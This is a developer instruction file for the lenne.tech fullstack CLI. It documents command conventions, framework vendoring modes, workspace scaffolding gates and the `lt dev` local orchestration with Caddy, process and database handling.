# lenne.tech CLI

## WHAT: Project Overview

A TypeScript CLI built with [Gluegun](https://infinitered.github.io/gluegun/) for fullstack development with NestJS backends and Nuxt frontends.

```
src/
├── commands/          # CLI commands (organized by category)
├── extensions/        # Toolbox extensions (config.ts, git.ts, etc.)
├── interfaces/        # TypeScript interfaces
└── templates/         # EJS templates for code generation

schemas/               # JSON Schema for IDE support
docs/                  # Command and configuration docs
__tests__/             # Vitest tests (vitest.config.mts)
```

## WHY: Purpose

Automates repetitive fullstack development tasks: project scaffolding, module generation, git workflows, deployment setup.

## HOW: Development Workflow

### Before Making Changes
1. Read 2-3 similar commands in `src/commands/` first
2. Check @src/interfaces/lt-config.interface.ts for config structure
3. Run `npm test` after changes

### Common Commands
```bash
npm test                    # Run all tests
npm test -- -t "pattern"    # Run specific tests
npm run lint                # Check code style
npm run build               # Compile TypeScript
```

## Architecture Decisions

Why the code is built the way it is lives in `docs/adr/` (index: `docs/adr/README.md`), one ADR per
decision. Before changing architecture, dependencies, the data model, API contracts, permissions or
infrastructure, check the accepted ADRs there.

- A change that contradicts an accepted ADR is made only when the task explicitly orders that
  change, or after the developer explicitly approves it; a new ADR then supersedes the old one.
  Otherwise name the conflict (which ADR, its reason, what would change) and ask.
- A new decision with lasting consequences gets its ADR in the same change as the code.
- ADRs are committed: no secrets, credentials or personal data.

---

## Critical Rules

**IMPORTANT: Follow these rules exactly.**

### Command Structure
- Description: MAX 30 chars, no parameter hints, start with verb
- Alias: Single letter preferred
- Return: ALWAYS return descriptive string for tests
- Exit: Use `process.exit()` only if NOT from menu

```typescript
const Command: GluegunCommand = {
  alias: ['x'],
  description: 'Short action description',  // MAX 30 chars!
  name: 'command-name',
  run: async (toolbox: ExtendedGluegunToolbox) => {
    // Implementation...

    if (!toolbox.parameters.options.fromGluegunMenu) {
      process.exit();
    }
    return `completed action for ${name}`;  // REQUIRED for tests
  },
};
```

### Config Priority (highest to lowest)
1. CLI parameters (`parameters.options.xxx`)
2. Command config (`ltConfig?.commands?.category?.command?.option`)
3. Global defaults (`config.getGlobalDefault(ltConfig, 'option')`)
4. Interactive input or hardcoded defaults

### Adding Config Options
Update ALL of these files:
1. `src/interfaces/lt-config.interface.ts`
2. `schemas/lt.config.schema.json`
3. `src/commands/config/validate.ts` KNOWN_KEYS
4. `docs/lt.config.md`

### noConfirm Pattern
```typescript
const noConfirm = config.getValue({
  cliValue: parameters.options.noConfirm,
  configValue: ltConfig?.commands?.git?.create?.noConfirm,
  defaultValue: false,
  globalValue: config.getGlobalDefault(ltConfig, 'noConfirm'),
});

if (!noConfirm && !(await confirm('Proceed?'))) return;
```

### Templates
**IMPORTANT: Use EJS templates for multi-line output**, not string arrays.
- Templates location: `src/templates/`
- See @src/templates/completion/ for examples
- `src/templates/vendor-scripts/` ships `migrate-store.js`, which
  `convertCloneToVendored` writes into a vendored project's
  `migrations-utils/migrate.js` at conversion time (probes for the compiled
  migration helper, else registers ts-node, then resolves the Mongo URI via the
  starter's `migrations-utils/mongo-uri.js`) — and which
  `healVendorMigrateStore` (`src/lib/heal-vendor-migrate-store.ts`, run from
  `lt fullstack update`) re-writes for older projects still carrying an
  unguarded top-level ts-node require. Next to it, `ts-compiler.js` becomes the
  project's `migrations-utils/ts-compiler.js` (hands over to the vendored core's SWC
  loader from nest-server 12 on, else ts-node with `skipProject`, see the Gotcha "A
  file the CLI writes into a TypeScript project must not inherit its tsconfig"); `healVendorTsCompiler` replaces the one version earlier CLIs
  generated. Both are **NOT** linted by the CLI's own
  ESLint (the whole `src/templates/**` tree is ignored — see
  `eslint.config.mjs`). The former three maintenance scripts
  (`check-vendor-freshness.mjs`, `sync-from-upstream.ts`,
  `propose-upstream-pr.ts`) were removed: the freshness check is now an
  inline `check:vendor-freshness` one-liner in the generated `package.json`,
  and the sync / contribute flows are handled by the
  `nest-server-core-updater` / `nest-server-core-contributor` agents.
- The report-driven check runner (`scripts/check.mjs` + the modules it
  imports, currently `build-test-gate.mjs` and
  `lib/{ansi,audit-report,workspace-packages}.mjs`) is NOT a template here.
  lt-monorepo owns it, and nothing in this repo carries a copy.
  `lt fullstack init` delivers it via the `lt-monorepo` clone;
  `lt fullstack update` fetches the NEWEST lt-monorepo release tag at run time
  (`fetchCheckWrapperRelease`, `src/lib/check-wrapper-release.ts`) and installs
  it through `healCheckWrapper` (`src/lib/heal-check-wrapper.ts`); `lt dev
  doctor` reports drift against the same release. Until 2026-11-04 the CLI
  bundled a pinned copy (`src/templates/check/` + `lt-monorepo-pin.json`), so
  every lt-monorepo release needed a CLI release before `update` passed it on,
  and `init` (lt-monorepo main) and `update` (the pin) put different versions
  into projects. Before the pin, the hand-kept copy once lagged two releases
  behind and `update` DOWNGRADED new projects with it.
  **A release TAG (`vX.Y.Z`, no prerelease), never main**: the marker only moves
  on a release, so main after v3.17.2 still reads 3.17.2 with other content; a
  tag names exactly one. The fetch fails CLOSED and the project keeps its
  wrapper when the remote is unreachable (`ls-remote` exit code checked; an
  empty list is not "no tags"), has no release tag, the marker on line 2 is not
  the tag's version, or the wrapper STARTS a sibling it does not import
  (`spawnedSiblings`, see the import-closure Gotcha). git runs with
  `GIT_TERMINAL_PROMPT=0`, timeouts and without the hook `GIT_*` variables.
  `LT_CHECK_WRAPPER_SOURCE` (git URL or local path) replaces GitHub, for a
  mirror or a test fixture; the vitest setup points it at a path that does not
  exist, so no test reaches the network.
  The `// @lt-check-wrapper <version>` marker (same regex as `MARKER_RE` in
  lt-monorepo's `scripts/check-wrapper-version.test.mjs`) names the lt-monorepo
  RELEASE, never a project's version. To keep the two apart, `lt fullstack init`
  resets the cloned root `package.json` version to `0.0.0` (`setPackageVersion`);
  before, every new project started with the template's release number, which
  `lt status` reported as the project's version. Heal replaces a project wrapper only when
  the release is NEWER or the project wrapper is unmarked. A newer wrapper, an
  unrecognised marker, or the SAME release with different content is kept —
  overwriting on a tie would turn back later fixes in a project created from
  main. Doctor reports those cases as INFO via the same `keptWrapperReason`,
  never as "run lt fullstack update".
  Both act at a WORKSPACE ROOT only (`isWorkspace` in `update.ts`,
  `layout.workspace` in doctor): `projects/api` and standalone starters ship
  their own, unmarked `scripts/check.mjs`, which heal would read as legacy —
  `lt fullstack update` run from `projects/api` replaced the API's check with
  the root wrapper and the starter's own tests failed on its content.
  The wrapper's CONTENT is tested in lt-monorepo (`scripts/*.test.mjs`); this
  repo tests fetching and installing it, against fixture repositories.
  `__tests__/check-wrapper-release-e2e.manual.ts` installs the real newest
  release and loads it in Node (`npm run test:manual`, needs network).
  Mode-agnostic — it neither reads nor generates framework source, so it
  needs no row in the vendor/npm tables below.

### Vendor vs npm mode — key touchpoints

Backend api projects created by the CLI run in one of two framework
consumption modes. Every code path that generates or reads framework
source code must be mode-aware:

| Concern | File | Notes |
|---|---|---|
| Detection | `src/lib/framework-detection.ts` | `isVendoredProject()`, `detectFrameworkMode()`, `getFrameworkImportSpecifier()`, `getFrameworkRootPath()`, `findProjectDir()` |
| Init (fullstack) | `src/commands/fullstack/init.ts` | `--framework-mode npm\|vendor`, `--framework-upstream-branch`, `--dry-run`; resolves mode and plumbs to `setupServerForFullstack` |
| Init (standalone) | `src/commands/server/create.ts` | Same flags; plumbs to `setupServer` |
| Vendor transform | `src/extensions/server.ts#convertCloneToVendored` | Clones upstream nest-server, flatten-fixes core, rewrites consumer imports (ts-morph), merges deps dynamically and raises the pins the project shares with the core (`src/lib/align-framework-pins.ts`, the starter's `pnpm run update` rule), adopts every nest-server `allowBuilds` decision the project has not made yet, and its `peerDependencyRules.allowedVersions` rules for packages the project depends on after the merge (`adopt-upstream-{build-allowlist,peer-rules}.ts`), writes VENDOR.md, copies vendor scripts, hooks check:vendor-freshness |
| Vendor core essentials | `src/extensions/server.ts#restoreVendorCoreEssentials` | Restores graphql-* deps after processApiMode REST strips them |
| Runtime-helper config | `src/config/vendor-runtime-deps.json` | Upstream devDeps that must be promoted to dependencies (the better-auth trio; from nest-server 12.10.0 `ai`, `@nestjs/ai`, `@nestjs/resilience`). An entry added before the nest-server release that ships it gets that version in `runtimeHelpersSince`: the cross-repo test reads the sibling `../nest-server` checkout and would otherwise fail on every checkout from before the release |
| Vendor E-Mail templates | `src/extensions/server.ts#convertCloneToVendored` (copy mapping) | Upstream `src/templates/` is placed at `<project>/src/templates/` — deliberately **outside** `src/core/` — because the runtime resolver in `src/core/modules/better-auth/core-better-auth-email-verification.service.ts` uses `__dirname + '../../../templates'` and must match the relative layout of npm mode. Also keeps project-specific E-Mail customization outside the vendored framework tree. Never move these under `src/core/templates/`. |
| Vendor markdown helper | `src/lib/markdown-table.ts` | `formatMarkdownTable(headers, rows)` produces oxfmt-compatible padded-column Markdown tables for VENDOR.md. Remember: no trailing newline in `.md` files (oxfmt strips it), so omit the final `''` before `.join('\n')`. |
| Template imports | `src/templates/nest-server-{module,object,tests}/*.ejs` | All use `<%= props.frameworkImport %>` placeholder — the generator computes the correct relative path per file |
| Generators | `src/commands/server/{module,object,test,add-property}.ts` | Inject `frameworkImport` via `importFor(target)` helper; `add-property` looks up existing imports by both specifier forms |
| Permissions scanner | `src/commands/server/permissions.ts` | `loadScanner()` falls back to `dist/src/core/modules/permissions/` in vendor mode |
| Update command | `src/commands/fullstack/update.ts` | Detects mode and prints the correct `/lt-dev:backend:…` agent entry point |
| Status command | `src/commands/status.ts` | Reports `Framework: npm (...)` or `Framework: vendor (src/core/, VENDOR.md)` |
| Integration test | `scripts/test-vendor-init.sh` | 4 scenarios (1 npm + 3 vendor), ~120 assertions total incl. dry-run pre-check; vendor scenarios additionally assert Modification Policy content + template path (`src/templates/` present, `src/core/templates/` absent) |

### Vendor vs npm mode — frontend key touchpoints

Frontend (Nuxt) projects can also run in npm or vendor mode for
`@lenne.tech/nuxt-extensions`. The vendor location is `app/core/`
instead of `src/core/`. No flatten-fix is needed.

| Concern | File | Notes |
|---|---|---|
| Detection | `src/lib/frontend-framework-detection.ts` | `isVendoredAppProject()`, `detectFrontendFrameworkMode()`, `getFrontendFrameworkRootPath()`, `findAppDir()` |
| Init (fullstack) | `src/commands/fullstack/init.ts` | `--frontend-framework-mode npm\|vendor`; calls `convertAppCloneToVendored` after frontend setup |
| Vendor transform | `src/extensions/frontend-helper.ts#convertAppCloneToVendored` | Clones upstream nuxt-extensions at the tag of the version the app pins (`pinnedNuxtExtensionsVersion`, `src/lib/vendor-upstream-ref.ts`; an explicit ref wins, a pin without a tag is an error, never the default branch, which carries merged but unreleased work), copies module.ts + runtime/, rewrites nuxt.config.ts + consumer imports (regex), merges deps, writes VENDOR.md |
| Reverse transform | `src/extensions/frontend-helper.ts#convertAppToNpmMode` | Restores npm dep, rewrites imports back, deletes app/core/ |
| Convert command | `src/commands/frontend/convert-mode.ts` | `lt frontend convert-mode --to vendor\|npm` |
| Update command | `src/commands/fullstack/update.ts` | Detects frontend mode, prints mode-specific instructions |
| Status command | `src/commands/status.ts` | Reports frontend framework mode |
| Runtime-helper config | `src/config/vendor-frontend-runtime-deps.json` | Currently empty (nuxt-extensions has minimal deps) |

### Angular frontend (ng-base-starter + `@lenne.tech/ng-base`) — key touchpoints

Angular is a first-class alternative to Nuxt (plan settled 2026-11-05/06 with the
ng-base, ng-base-starter and lt-monorepo sessions). The starter is FLAT (repo root
= app). ng-base vendors into `projects/app/src/core/` and is reached through
tsconfig `paths`, so **no import is rewritten** in either direction. The mapping is
DERIVED from the library's own declaration of its entry points, never assumed. From
ng-base 22.2.0 (`@angular/build:library`, agreed with the ng-base session 2026-12-02) that is
`projects/ng-base/package.json#exports`, which the conversion writes verbatim into
`src/core/ng-base.exports.json` (`NG_BASE_EXPORTS_FILE`, a contract with lt-dev's
`ng-base-paths.mjs` and the core agents; no `package.json` in `src/core/`, which Renovate,
audits and Node's self-reference resolution would read as a package). Up to 22.1.x it is
every `ng-package.json` (root → `@lenne.tech/ng-base`, `<entry>/` →
`@lenne.tech/ng-base/<entry>`, each onto its `lib.entryFile`). The exports win when both are
there (a sync that stopped halfway). `--frontend-framework-copy` in npm mode finds the build
at the library's `outputPath` in `angular.json`, else the ng-packagr `dest`. ng-base tags
carry a `v` (`v22.0.0`), nuxt-extensions tags do not. lt-dev commands (W5):
`/lt-dev:frontend:update-ng-base-core` and `/lt-dev:frontend:contribute-ng-base-core`
(agents `ng-base-core-updater` / `-contributor`), which the vendor notices name.

| Concern | File | Notes |
|---|---|---|
| Framework detection | `src/lib/frontend-kind.ts` | `detectFrontendKind()` (`nuxt.config.*` / `angular.json`, then the framework package), `detectFrontendFramework()` (kind + lt-library mode), `findFrontendAppDir()`. Used by status, update, both convert-modes, deployment create, lt dev |
| Vendor transform (both ways) | `src/lib/ng-base-vendor.ts` + `frontend-helper.ts#convertAngularAppToVendored` / `#convertAngularAppToNpmMode` | Source: `--frontend-framework-copy <path>` (local checkout, WORKING TREE, for unreleased work), else `--upstream-branch`, else the tag of the pinned version, else the default branch. Copies `projects/ng-base/` minus `package.json`/`tsconfig*`/specs/`test-setup.ts`/README (the `ng-package.json` files stay), never through a symlink; JSONC-safe tsconfig edit; stylesheet `@import`s of the package are rewritten too (`rewriteNgBaseStyleImports`: tsconfig `paths` reach TypeScript only, `@tailwindcss/postcss` resolves CSS from `node_modules` only, so without it a vendored app fails `ng build`); the library's peers become app dependencies (`@playwright/test` → dev). A library `CLAUDE.md` / `AGENTS.md` is not copied (it would hand the app's agents the library's own dev rules). npm mode with `--frontend-framework-copy` makes the dependency an INJECTED `file:<dist>` (`applyLocalNgBaseDependency`), never a link: a linked dist resolves `@angular/core` from the ng-base checkout, two Angular copies run, SSR fails with NG0203. An ng-base `VENDOR.md` must never name `@lenne.tech/nest-server`: `isVendoredProject` would read the app as a vendored API (both live in `src/core/`, test pins it) |
| App setup | `frontend-helper.ts#setupAngular` | Standalone (`lt frontend angular`) and workspace (`{ workspace: true }`) alike, except link mode: `removeAngularStarterRepoFiles` (`ANGULAR_STARTER_REPO_ONLY`: `.github`, `CHANGELOG.md`, the starter's docs section `docs/index.md`, `docs/.navigation.yml` and `docs/1.guide/` (the app keeps the rest of `docs/`), `extras`, `migration-guides`, `.release-it*`, `scripts/release*`, `package-lock.json`, the agreed exhaustive list) and `package-name.ts#applyScaffoldIdentity` (`name` = `packageName`, default `app`, standalone passes the directory name because `lt dev` derives its slug from it; `version` `0.0.0`; `description`/`repository`/`homepage`/`bugs` dropped). Until 2026-11-11 only the workspace path did either, and a standalone app shipped the starter's CI, release workflow and identity. A workspace also always loses husky. simple-git-hooks/lint-staged stay, as in the Nuxt template; `prepare` goes only when it runs husky or in a workspace, whose root owns the hooks (until 2026-11-11 it went unconditionally, so a standalone app's `simple-git-hooks` never installed) |
| Mode default | `src/lib/frontend-mode-resolution.ts` | One chain for init AND add-app (add-app defaulted to npm before): `--frontend-framework-mode` > `--framework-mode` > config > `vendor`. Standalone `lt frontend angular` defaults to npm, like `lt server create` |
| Root CLAUDE.md + README.md | `src/lib/frontend-claude-blocks.ts` | `<!-- lt:frontend nuxt\|angular -->…<!-- /lt:frontend -->` in both files, applied by init and add-app (lt-monorepo owns them, its `scripts/claude-md-frontend-blocks.test.mjs` mirrors the START/END regexes: change both together). Unbalanced markers → file untouched + warning |
| lt dev | `dev-env.ts`, `dev-identity.ts#detectStandaloneKind`, `dev-test-session.ts#buildTestAppEnv`, `dev-patches.ts#patchClaudeMd` | `NG_*` next to `NUXT_*` for every app; `angular.json` marks an app; the test build gets `NG_OUTPUT_DIR=.output-test` (shim `<dir>/server/index.mjs`, so entry lookup and teardown need no Angular case); the CLAUDE.md URL block names `NG_*` only for an Angular app, a Nuxt block stays byte-identical. `.angular` is in `GENERATED_PATHS` and `**/.angular` in the root `.dockerignore` |
| Deployment | `src/commands/deployment/create.ts` | Prints `NG_PUBLIC_API_URL`/`NG_API_URL`/`NG_PUBLIC_SITE_URL` as stage env; nothing is patched (the former `angular-environments.ts` patcher is gone, see the Gotcha below) |

**Golden rule:** Never hard-code `'@lenne.tech/nest-server'` as a
specifier in generated code or `node_modules/@lenne.tech/nest-server/`
as a path in command logic. Always derive the specifier via
`getFrameworkImportSpecifier(projectDir, sourceFilePath)` and the root
path via `getFrameworkRootPath(projectDir)`.

### Incremental fullstack & workspace gate — key touchpoints

The fullstack workflow ships three "create" entry points that share
shape but target different starting states. The 4th column lists the
flag every command exposes for AI agents.

| Command | Use when | Output | Common flags |
|---|---|---|---|
| `lt fullstack init` | Fresh dir, want a new monorepo | `lt-monorepo` clone with `projects/api/` + `projects/app/` (auto-delegates to `add-api`/`add-app` if cwd is already a workspace with one half present) | `--name --frontend --api-mode --framework-mode --frontend-framework-mode --next --public --dry-run --noConfirm` |
| `lt fullstack add-api` | Workspace with `projects/app/` only | Adds `projects/api/` | `--api-mode --framework-mode --framework-upstream-branch --api-branch --api-copy --api-link --next --public --dry-run --skip-install --noConfirm` |
| `lt fullstack add-app` | Workspace with `projects/api/` only | Adds `projects/app/` | `--frontend --frontend-framework-mode --frontend-branch --frontend-copy --frontend-link --next --public --dry-run --skip-install --noConfirm` |

The standalone scaffolders are workspace-aware: when run inside a
fullstack workspace they refuse non-interactive callers (KI/CI
default — fail loud) and steer them at the matching `add-*` command.

| Standalone command | In-workspace replacement | Refusal trigger |
|---|---|---|
| `lt server create` | `lt fullstack add-api` | non-interactive (TTY off OR `--noConfirm`) without `--force` |
| `lt frontend nuxt` | `lt fullstack add-app --frontend nuxt` | same |
| `lt frontend angular` | `lt fullstack add-app --frontend angular` | same |

| Concern | File | Notes |
|---|---|---|
| Workspace marker detection | `src/lib/workspace-integration.ts#hasWorkspaceMarker` | Recognises `pnpm-workspace.yaml`, `package.json#workspaces` (npm/yarn/bun, both array and `{packages:[]}` shape), and `projects/` directory |
| Layout inspection | `src/lib/workspace-integration.ts#detectWorkspaceLayout` | Reports `{ hasWorkspace, hasApi, hasApp }`. Used by `init` for auto-delegation and by the gate for the "already exists" hint |
| Upward search | `src/lib/workspace-integration.ts#findWorkspaceRoot` | Walks parent dirs (max 6 levels) looking for any marker — used by sub-project detection |
| Sub-project detection | `src/lib/workspace-integration.ts#detectSubProjectContext` | Returns `{ kind: 'api'\|'app', workspaceRoot, subProjectDir }` when cwd is inside `projects/api/` or `projects/app/` |
| Non-interactive heuristic | `src/lib/workspace-integration.ts#isNonInteractive` | True when `--noConfirm` OR stdin is not a TTY — catches AI agents that don't pass `--noConfirm` |
| Gate decision | `src/lib/workspace-integration.ts#shouldProceedAsStandalone` | Pure function — input: `{ force, nonInteractive, projectKind, suggestion, userConfirmed? }`, output: `{ proceed, reason? }` |
| Gate runner | `src/lib/workspace-integration.ts#runStandaloneWorkspaceGate` | Side-effecting wrapper: prints, prompts, errors, calls `process.exit(1)` on refusal. Used identically by all three standalone commands |
| `lt status` | `src/commands/status.ts` | Reports the workspace layout (`Workspace: yes`, `projects/api`, `projects/app`) so users can quickly see what's missing |
| API/app bridges | `src/lib/workspace-integration.ts#writeApiConfig`, `runExperimentalNestBaseRename` | Glue between `extensions/server.ts` primitives and `lt.config.json` / `bun run rename` post-processing in `add-api` |
| Workspace-root normalisation | `src/lib/workspace-integration.ts#finalizeWorkspaceRoot` | Called by all three scaffolders. Hoists pnpm config + the `packageManager` pin, drops nested lockfiles, guarantees a root `.dockerignore`. Returns `{ conflicts }` — disagreements it refuses to resolve silently — which callers MUST surface via `reportWorkspaceConflicts` (twice: the first printout is buried by the install output) |

**Override mechanism for power users:** every standalone command
accepts `--force` to bypass the workspace gate. Combine with
`--noConfirm` (`--noConfirm --force`) to silently produce a
side-by-side standalone clone inside an existing workspace. AI agents
should not pass `--force` unless the user explicitly asked for a
side-by-side standalone tree.

### Local dev orchestration (`lt dev`) — key touchpoints

Run multiple lt projects in parallel without port collisions or cross-wiring.
**URL-first**: every project gets stable HTTPS URLs (`<slug>.localhost`,
`api.<slug>.localhost`) served by Caddy, which proxies to opaque internal
ports. Developers and Claude Code never see the internal ports.

| Concern | File | Notes |
|---|---|---|
| Identity (slug + subdomains) | `src/lib/dev-identity.ts` | `projectSlug` reads `package.json` "name" (scope stripped, slugified); `buildIdentity` enumerates `projects/api`/`projects/app` (monorepo) or detects `config.env.ts`/`nuxt.config.ts` (standalone). `dev-ticket.ts#resolveDevIdentity` suffixes it: `--ticket` > `.lt-dev/ticket` marker > a linked git worktree without marker (`<slug>-wt-<folder>`, DEV-4564, see the Gotcha "A worktree without a ticket gets a stack of its own") > the plain identity. |
| ENV builder | `src/lib/dev-env.ts` | Single source of truth for `BASE_URL`, `APP_URL`, `NUXT_API_URL`, `NUXT_PUBLIC_*`, their Angular counterparts `NG_API_URL` / `NG_PUBLIC_*` (same values, set for every app; `NG_PUBLIC_STORAGE_PREFIX` has no Nuxt counterpart since 1.60.0, because nothing in the Nuxt stack reads `NUXT_PUBLIC_STORAGE_PREFIX`), `NUXT_SESSION_PASSWORD`, `NSC__MONGOOSE__URI`, `DATABASE_URL`, and — API only, from the optional `databases` input — `NSC__DATABASE__URL` / `NSC__DATABASE__OWNER_URL`. `databases.mongo: false` (an API on SQL alone) suppresses `NSC__MONGOOSE__URI`; a SQL project (`sql` or `sqlProblem`) gets no `DATABASE_URL`. **Always URLs, never bare ports.** `NUXT_PUBLIC_API_PROXY=false` because Caddy + cookie-domain make vite-proxy obsolete. `NUXT_SESSION_PASSWORD` resolves shell export → the app's own `.env` (via the optional `appDir` input) → a fallback derived as `HMAC-SHA256(machine salt, 'lt-dev:session:<slug>')`, 32 hex chars; the salt lives at `~/.lenneTech/dev-session-salt` (0600, override `LT_DEV_SESSION_SALT_PATH`). Bind addresses are forced to loopback, over any shell value: `HOST` / `NITRO_HOST` for both components, plus `BIND_ADDRESS` / `NSC__HOSTNAME` for the API, see the Gotcha "Caddy's loopback guard does not cover the internal ports". |
| SQL databases (nest-server 12.1+) | `src/lib/dev-sql.ts` + `src/templates/dev-sql/runner.cjs` | Projects on PostgreSQL / MySQL / MariaDB. `detectDatabaseSetup` reads the SQL URL in the API's own precedence (shell → API `.env` → `database` literal in `config.env.ts`, from the AST) — never from a `pg`/`mysql2` dependency. `planStackDatabases` derives the stack's URLs (only the database path changes; the base dev stack keeps the configured database, tickets/test stacks get `dbName`), refuses a non-local host, a name PostgreSQL would truncate (>63) and a stack name equal to the configured database. `ensureSqlDatabase` creates it as the owner role and grants the app role (`CONNECT` / row privileges); `listSqlDatabaseNames` / `dropSqlDatabases` serve `lt ticket stop`, `lt dev prune` and the `lt dev up` sweep, behind `localSqlSource` (local servers only) and `sqlRemovalTargets` (never the configured database, re-checked inside `dropSqlDatabases`). The runner is a plain `.cjs` started with `process.execPath`, loads the PROJECT's driver, takes every value from env, quotes identifiers and passes accounts as parameters. Real-server check: `__tests__/dev-sql-e2e.manual.ts`. Registry entries of SQL projects carry credential-free `dbUrls` (`registryDbUrls`). |
| Registry + session state | `src/lib/dev-state.ts` | Central registry `~/.lenneTech/projects.json` (override via `LT_DEV_REGISTRY_PATH`); per-project session at `<root>/.lt-dev/state.json`. Atomic writes; PID validation gate via `isValidPid` / `isPidAlive`. |
| Caddy integration | `src/lib/caddy.ts` | One block per project, marked with `# >>> lt-dev:<slug> >>>`/`# <<<`. `upsertProjectBlock` is idempotent; `removeProjectBlock` is a no-op when absent. Caddyfile path overridable via `LT_DEV_CADDYFILE`. Every site block carries `@lt_remote not remote_ip 127.0.0.0/8 ::1` + `abort @lt_remote`, so stacks are not reachable from the LAN (the `lt dev test` seed admin's password is in this public repo). In WSL2 NAT networking `loopbackGuardLines` adds the Windows host (`wsl.ts#wslWindowsHostAddress`, the VM's default gateway, re-read per process because it changes with every WSL restart). It fails CLOSED: only when `wslinfo --networking-mode` says `nat`, never in a container (`/.dockerenv`, `/run/.containerenv`): a Docker container on a WSL2 kernel reads as WSL, and its gateway is the Docker bridge that forwards published ports from the LAN; `LT_DEV_WSL_HOST_ADDRESS` (an address or `none`) overrides the detection, and the test setup pins it to `none` so no suite depends on the host it runs on; `addLoopbackGuards` replaces a guard for another address set instead of skipping it. **Never** use a global `default_bind 127.0.0.1 [::1]` instead: see the Gotcha "`caddy validate` passing is not Caddy binding". Every write goes through `migrateCaddyfile`: it deletes the line 1.51.0/1.51.1 wrote, adds the guard to every block between lt's markers AND the owner marker (`log lt-dev-owner { output discard }`), in one step. `reloadCaddy` / `stopOwnCaddy` act only on a Caddy `detectCaddyOwner` calls ours: see the Gotcha "`lt dev` never touches a Caddy it did not start". The admin API address is `paths.admin` (`LT_DEV_CADDY_ADMIN`, default `127.0.0.1:2019`); the test setup points it at a dead port. The daemon is owned by `lt dev install` (see `dev-service.ts`) — **never** rely on `brew services caddy`: its plist hardcodes `--config /opt/homebrew/etc/Caddyfile` and crash-loops against our location, which is the bug that originally blocked the first real `lt dev install`. |
| VS Code memory profile | `src/commands/dev/vscode.ts` + `src/lib/vscode-settings.ts` | `lt dev vscode` (alias `vsc`) tunes the USER `settings.json` of VS Code / Insiders / Cursor / VSCodium. Machine-level, not project-level — no registry or Caddy involvement. JSONC-aware via `jsonc-parser` (lazy-required, since gluegun loads every command on every `lt` run) so comments survive; refuses an unparseable file or a symlink; keeps the FIRST `settings.json.bak`. Object-valued exclude maps are MERGED on apply (user entries win) and SUBTRACTED on `--revert`, so an undo never removes a hand-maintained exclusion. `MEMORY_PROFILE` targets the per-root SEMANTIC TS servers and excludes `**/.nuxt*/**` / `**/.output*/**` (segment globs — the bare names miss `.nuxt-test`); `EXCLUDED_FROM_PROFILE` records three commonly recommended keys that were ruled out, surfaced by `--explain`. `--dry-run` uses presence-as-intent (`isPreventingFlagSet`), not `=== true`, because it PREVENTS a write; `--noConfirm` must be an explicit CLI flag — a repo-local `lt.config.json` must not silence a prompt guarding a machine-global write. |
| Caddy service lifecycle | `src/lib/dev-service.ts` + `src/commands/dev/{install,uninstall}.ts` + `src/lib/dev-caddy-gate.ts` | Per-OS runner, chosen by `caddyLaunchMode()`. macOS: per-user LaunchAgent `~/Library/LaunchAgents/tech.lenne.lt-dev-caddy.plist` via `launchctl bootstrap gui/<uid>`. Linux: `~/.config/systemd/user/lt-dev-caddy.service` via `systemctl --user enable --now`. Windows and Linux without systemd (`on-demand`; `isSystemdBooted` = `/run/systemd/system` exists, so WSL2 without `[boot] systemd=true` and containers): no service; `startCaddyOnDemand` runs `caddy run --config <ours>` via `spawnDetached` (log `~/.lenneTech/caddy.log`), from `lt dev install` and from `ensureLtDevCaddy`, the one gate `lt dev up/test/tunnel` pass before relying on Caddy (repair Caddyfile → start on Windows → refuse a foreign Caddy). `isMachinePrepared` there means "our Caddyfile exists". Render helpers (`renderLaunchAgentPlist`, `renderSystemdUnit`) are pure + unit-tested; side-effecting ops accept an injectable `ShellRunner`. **Critical:** plist sets `HOME=$userHome` env so caddy persists its CA under `~/Library/Application Support/Caddy/`, not the launchd-empty default. `userHome()` is `process.env.HOME || homedir()` because real `os.homedir()` on macOS goes through `getpwuid()` and ignores HOME — required so test files can redirect side-effects to a tmpdir. The `caddy trust` instructions surfaced to users **must** include `-E HOME="$HOME"` for the same reason in sudo context. |
| install↔init auto-chaining | `src/lib/dev-bootstrap.ts` (predicates) + `src/lib/dev-install-helper.ts` (`runInstall`) + `src/lib/dev-migrate-helper.ts` (`runMigrate`/`printMigrateResult`) + `src/commands/dev/{install,init}.ts` | `lt dev init` runs install first when `!isMachinePrepared()`; `lt dev install` runs init after when `isLtDevProject() && !isProjectInitialized()`. Non-recursive by construction: commands call the *helpers*, never each other. Opt-outs: `--skip-install` (init), `--skip-init` (install). `runInstall` must NOT call `process.exit`. |
| Process management | `src/lib/dev-process.ts` | `spawnDetached` keeps the Claude Code session unblocked (logs to `<root>/.lt-dev/{api,app}.log`); it wraps the command in `/bin/sh -c 'ulimit -n …; exec "$0" "$@"'` to raise `RLIMIT_NOFILE` before exec (fixes EMFILE chokidar-watcher crashes on boot) — `exec` keeps the recorded PID/process-group identical, and `"$0" "$@"` passes cmd+args verbatim (injection-safe). **Windows:** a `node -e` trampoline (`windowsTrampoline`) sits in front of the command. Without it the log stays EMPTY: `detached` starts `cmd.exe` (every `.cmd` shim, `pnpm.cmd` included) without a console, the console program below it gets a new one, and Windows replaces the std handles `cmd.exe` only inherited, so the output goes to an extra console window instead (measured on windows-latest: 0 bytes vs. child + grandchild lines with the trampoline; `__tests__/dev-log-capture.test.ts` goes red on the old path). The recorded pid there is the trampoline's; `taskkill /T` from it reaches the tree. `killProcessGroup` uses negative-PID SIGTERM to reach the Nest watcher + Vite + Nuxt children. Single-call `listenSnapshot` for multi-port lsof. Foreground helpers: `runChildInherit` (synchronous-feel child with inherited stdio — build/test runners) and `waitForHttp` (curl-based readiness probe over HTTPS; treats any 1xx-5xx as up). **The recorded pid is not the component** (DEV-3153): `isProcessTreeAlive` and `terminateProcessGroup` count the pid's whole process group (signal-0 probe, POSIX), because a `pnpm` wrapper can exit while the server it started keeps the port; `lt dev down` and the test teardown stop such a group instead of calling it "already dead", but only after `groupRunsInside` confirmed that every member runs inside the project: a session file that outlived its processes (reboot, killed `lt`) can name a pid whose number is now the id of an unrelated group whose leader exited too (login shells' jobs, app helpers; 74 such groups on one Mac, 2026-12-10). **A stored pid is signalled only with proof of identity:** the session records each process's start time next to its pid (`pidStarts`, `dev-state.ts#startTimeToRecord` → `processStartTime`: Linux boot id + field 22 of `/proc/<pid>/stat`, else `ps -o lstart=` under `LC_ALL=C TZ=UTC`; never asked on Windows). `dropStalePids` runs before `lt dev down`, the test teardown and `lt dev up` act on a session: a live pid whose start differs (the OS handed the number on after a reboot or crash) or cannot be read is never signalled, leaves the session and is named. A pid without a recorded start (sessions written before, and every Windows session) keeps the checks above, which do not catch a reused pid that is alive. `sendToGroup` stays the only place in `src/` that addresses a negative pid (`__tests__/signal-guard.test.ts`). 